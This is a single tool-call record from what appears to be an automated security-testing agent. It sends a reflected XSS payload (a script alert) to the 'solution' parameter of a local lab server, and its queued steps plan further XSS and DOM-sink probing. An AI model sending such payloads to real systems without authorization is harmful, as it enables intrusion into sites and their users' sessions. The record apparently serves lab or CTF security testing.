# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 超时降timeout","directly_call_identifier":"xss_deep_page_solution_script","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"\u003cscript\u003ealert('XSS')\u003c/script\u003e","method":"POST","post-params":"solution=\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32858/page"},"identifier":"xss_deep_page_solution_script","next_movements":[{"content":"对 /page solution 参数提交 XSS payload 验证反射型执行","id":"xss_deep_page_solution","op":"add"},{"id":"xss_deep_page_solution","op":"doing"},{"content":"对根路径 / 的疑似参数提交 XSS payload","id":"xss_deep_root_params","op":"add"},{"content":"使用浏览器真实执行验证弹窗","id":"xss_browser_verify","op":"add"},{"content":"检查 DOM 操作入口如 location.hash/document.write","id":"xss_dom_check","op":"add"}],"server_name":""}
```

